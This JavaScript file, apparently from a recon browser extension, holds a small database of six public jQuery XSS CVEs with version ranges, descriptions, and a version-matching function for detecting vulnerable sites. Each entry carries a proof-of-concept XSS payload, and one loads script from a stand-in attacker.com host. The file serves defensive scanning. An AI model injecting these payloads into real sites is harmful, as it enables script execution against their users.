// AveOne Recon — jQuery XSS Vulnerability Database
// Autor: AndréV AveOne — aveone.com.br
// Apenas vulnerabilidades de XSS confirmadas com CVE público.
// Lógica de versão: comparação semântica rigorosa para zero falsos positivos.

const JQUERY_VULNS = [
  {
    id: 'CVE-2011-4969',
    affects: { lt: '1.6.3' },
    type: 'XSS',
    severity: 'HIGH',
    cvss: '6.1',
    title: 'XSS via location.hash',
    detail: 'jQuery < 1.6.3 — XSS através de location.hash não sanitizado. Permite injecção de HTML arbitrário quando o hash contém payload.',
    poc: 'https://example.com/#<img src=x onerror=alert(1)>',
    ref: 'https://nvd.nist.gov/vuln/detail/CVE-2011-4969',
  },
  {
    id: 'CVE-2012-6708',
    affects: { gte: '1.0.0', lt: '1.9.0' },
    type: 'XSS',
    severity: 'HIGH',
    cvss: '6.1',
    title: 'XSS via jQuery()',
    detail: 'jQuery 1.0–1.8.x — XSS ao passar string com tag HTML para o selector jQuery(). O construtor não distinguia selectores CSS de HTML.',
    poc: "jQuery('<img src=x onerror=alert(1)>')",
    ref: 'https://nvd.nist.gov/vuln/detail/CVE-2012-6708',
  },
  {
    id: 'CVE-2015-9251',
    affects: { lt: '3.0.0' },
    type: 'XSS',
    severity: 'MEDIUM',
    cvss: '6.1',
    title: 'XSS via Cross-Domain AJAX',
    detail: 'jQuery < 3.0.0 — Respostas de pedidos AJAX cross-domain com Content-Type text/javascript são executadas. Permite XSS se o atacante controla um domínio diferente.',
    poc: '$.get("https://attacker.com/xss.js")',
    ref: 'https://nvd.nist.gov/vuln/detail/CVE-2015-9251',
  },
  {
    id: 'CVE-2019-11358',
    affects: { lt: '3.4.0' },
    type: 'Prototype Pollution → XSS',
    severity: 'MEDIUM',
    cvss: '6.1',
    title: 'Prototype Pollution via $.extend()',
    detail: 'jQuery < 3.4.0 — $.extend(true, {}, payload) com __proto__ permite poluição de protótipo, podendo levar a XSS dependendo do uso da aplicação.',
    poc: '$.extend(true, {}, JSON.parse(\'{"__proto__":{"xss":"<img onerror=alert(1) src=x>"}}\'))',
    ref: 'https://nvd.nist.gov/vuln/detail/CVE-2019-11358',
  },
  {
    id: 'CVE-2020-11022',
    affects: { gte: '1.0.0', lt: '3.5.0' },
    type: 'XSS',
    severity: 'MEDIUM',
    cvss: '6.1',
    title: 'XSS via htmlPrefilter()',
    detail: 'jQuery 1.x–3.4.x — htmlPrefilter() não sanitizava correctamente tags auto-fechadas, permitindo XSS em chamadas a .html(), .append(), .prepend(), etc.',
    poc: "$('#el').html('<option><s id=\"</option><img onerror=alert(1) src=x>\">');",
    ref: 'https://nvd.nist.gov/vuln/detail/CVE-2020-11022',
  },
  {
    id: 'CVE-2020-11023',
    affects: { gte: '1.0.0', lt: '3.5.0' },
    type: 'XSS',
    severity: 'MEDIUM',
    cvss: '6.1',
    title: 'XSS via <option> em .html()',
    detail: 'jQuery 1.x–3.4.x — Passagem de HTML com elemento <option> para métodos DOM permite execução de scripts em browsers específicos.',
    poc: "$('#el').html('<option><s id=\"x</option><img onerror=alert(1) src=x>');",
    ref: 'https://nvd.nist.gov/vuln/detail/CVE-2020-11023',
  },
];

// Comparação de versão semântica rigorosa (sem falsos positivos)
// Retorna: -1 (a < b) | 0 (a == b) | 1 (a > b)
function semverCompare(a, b) {
  const pa = String(a).split('.').map(x => parseInt(x, 10) || 0);
  const pb = String(b).split('.').map(x => parseInt(x, 10) || 0);
  const len = Math.max(pa.length, pb.length);
  for (let i = 0; i < len; i++) {
    const diff = (pa[i] || 0) - (pb[i] || 0);
    if (diff !== 0) return diff < 0 ? -1 : 1;
  }
  return 0;
}

// Retorna lista de vulnerabilidades que afectam a versão fornecida.
// Validação rigorosa: só retorna se a versão for claramente < threshold.
function getJqueryVulns(version) {
  if (!version || !/^\d+\.\d+(\.\d+)?$/.test(version.trim())) return [];

  const v = version.trim();
  return JQUERY_VULNS.filter(vuln => {
    const { gte, lt } = vuln.affects;
    if (lt  && semverCompare(v, lt)  >= 0) return false; // v >= lt → não afectado
    if (gte && semverCompare(v, gte) <  0) return false; // v < gte → não afectado
    return true;
  });
}

// Exportar para uso no content.js
window.__AveOneJqVulns = { getJqueryVulns, JQUERY_VULNS };
